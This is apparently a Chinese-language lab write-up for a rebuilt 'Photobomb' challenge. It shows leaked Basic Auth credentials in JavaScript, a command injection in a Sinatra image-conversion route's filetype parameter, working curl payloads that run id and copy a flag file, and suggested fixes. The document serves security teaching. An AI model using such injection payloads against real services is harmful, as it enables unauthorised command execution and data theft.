# Image Conversion — Writeup

## 1. 确认目标服务与入口

以下命令均在攻击沙箱中执行。将 TARGET_IP 替换为当前实例的靶机 IP：

~~~bash
$ TARGET_IP=10.10.10.10
$ TARGET="http://$TARGET_IP"
$ AUTH='pH0t0:b0Mb!'
$ PHOTO='voicu-apostol-MWER49YaD-M-unsplash.jpg'
$ nmap -sC -sV -p 80 "$TARGET_IP"
~~~

访问首页，确认目标是 Photobomb 照片打印服务：

~~~bash
$ curl -i "$TARGET/"
HTTP/1.1 200 OK
~~~

打印页面受 HTTP Basic Authentication 保护：

~~~bash
$ curl -i "$TARGET/printer"
HTTP/1.1 401 Unauthorized
WWW-Authenticate: Basic realm="Photobomb Printer"
~~~

不要直接猜测凭据。先检查首页加载的 JavaScript：

~~~bash
$ curl -sS "$TARGET/photobomb.js"
~~~

代码中有技术支持账号线索：

~~~javascript
document.getElementsByClassName('creds')[0].setAttribute(
  'href',
  window.location.protocol + '//pH0t0:b0Mb!@' + window.location.host + '/printer'
);
~~~

使用发现的凭据访问打印页面：

~~~bash
$ curl -i -u "$AUTH" "$TARGET/printer"
HTTP/1.1 200 OK
~~~

页面提供照片、输出格式和尺寸选项。先提交一次正常请求，确认服务确实执行图片转换：

~~~bash
$ curl -sS -u "$AUTH" \
    --data-urlencode "photo=$PHOTO" \
    --data-urlencode "filetype=jpg" \
    --data-urlencode "dimensions=300x200" \
    "$TARGET/printer" -o /tmp/photobomb-normal.jpg
$ file /tmp/photobomb-normal.jpg
~~~

正常请求应返回 JPEG 文件。这一步确认我们访问的是实际图片处理功能，而不是仅根据页面内容推测漏洞。

## 2. 分析 filetype 参数

当前靶机的 Sinatra POST /printer 路由对 filetype 使用前缀匹配：

~~~ruby
if !filetype.match(/^(png|jpg)/)
  halt 500, 'Invalid filetype.'
end
~~~

随后应用将用户选择的参数拼接到输出文件名，并把包含该文件名的命令字符串传给 system()：

~~~ruby
filename = photo.sub('.jpg', '') + '_' + dimensions + '.' + filetype
command = 'convert source_images/' + photo + ' -resize ' + dimensions + ' resized_images/' + filename
system(command)
~~~

这里有两个关键问题：

1. 正则表达式只要求 filetype 以 jpg 或 png 开头，没有限制后续字符。
2. system() 接收到的是拼接后的命令字符串，shell 会解释其中的命令分隔符和重定向符号。

因此，输入以合法的 jpg 前缀开始，后面仍然可以包含额外的 shell 命令。

## 3. 验证命令执行身份

先执行 id，将输出写入 Web 服务已经公开的静态目录。这样可以通过 HTTP 读取结果，不需要反向 Shell：

~~~bash
$ ID_PAYLOAD='jpg; /usr/bin/id > public/ui_images/identity-proof.txt;#'
$ curl -sS -o /dev/null -u "$AUTH" \
    --data-urlencode "photo=$PHOTO" \
    --data-urlencode "filetype=$ID_PAYLOAD" \
    --data-urlencode "dimensions=777x555" \
    "$TARGET/printer"
$ curl -fsS "$TARGET/ui_images/identity-proof.txt"
uid=1000(wizard) gid=1000(wizard) groups=1000(wizard)
~~~

输出表明命令以 wizard 用户身份执行，而不是以 Nginx 或 root 身份执行。

注意，注入请求本身可能返回打印错误：应用在执行命令后，还会检查它预期的转换结果文件。由于 filetype 已经包含额外内容，最终文件名不再是正常的图片文件名。判断命令是否执行，应检查 identity-proof.txt，不要只依赖打印请求的 HTTP 状态码。

## 4. 获取 User Flag

确认命令执行身份后，将当前实例的 User Flag 复制到公开静态目录：

~~~bash
$ USER_PAYLOAD='jpg; /bin/cp /home/wizard/user.txt public/ui_images/user-proof.txt;#'
$ curl -sS -o /dev/null -u "$AUTH" \
    --data-urlencode "photo=$PHOTO" \
    --data-urlencode "filetype=$USER_PAYLOAD" \
    --data-urlencode "dimensions=600x400" \
    "$TARGET/printer"
$ curl -fsS "$TARGET/ui_images/user-proof.txt"
TTP{...}
~~~

TTP{...} 代表当前实例实际返回的 Flag，不要把示例占位符作为答案提交。

这里仍然是通过正常的 /printer HTTP 路由触发真实 system() 调用，再通过静态文件路由读取命令结果。没有使用 docker exec、容器文件挂载或测试专用 Flag 接口。

## 5. 漏洞根因与修复建议

问题不在于 ImageMagick 本身存在命令执行漏洞，而在于应用把用户可控的 filetype 拼接进 shell 命令。前缀校验不能保证整个参数安全。

修复建议：

- 使用参数数组调用子进程，避免通过 shell 解析拼接后的命令字符串。
- 对 filetype 使用完整白名单匹配，只允许 jpg 或 png。
- 对尺寸进行范围和格式校验，不要只检查数字与 x。
- 图片文件名应来自服务端维护的固定清单，输出路径由服务端生成。

## 当前实现与原题的差异

原题的 Sinatra 应用没有公开的官方源码仓库。当前 TTP Lab 根据公开页面、JavaScript、请求行为和公开 Writeup 独立重建业务路由。当前镜像使用 Alpine、Ruby/Sinatra、Nginx 和 ImageMagick；它不是原题 Ubuntu 主机的逐字节副本。

本题验证的是当前仓库中的真实 system() 调用和真实 ImageMagick 转换行为。

## 参考资料

- 0xdf， [HTB: Photobomb](https://0xdf.gitlab.io/2023/02/11/htb-photobomb.html)：原题侦察、JavaScript 凭据线索与 filetype 命令注入分析。
- [Ruby 2.7 — Kernel#system](https://docs.ruby-lang.org/en/2.7.0/Kernel.html#method-i-system)
- [ImageMagick — Command-line Processing](https://imagemagick.org/script/command-line-processing.php)
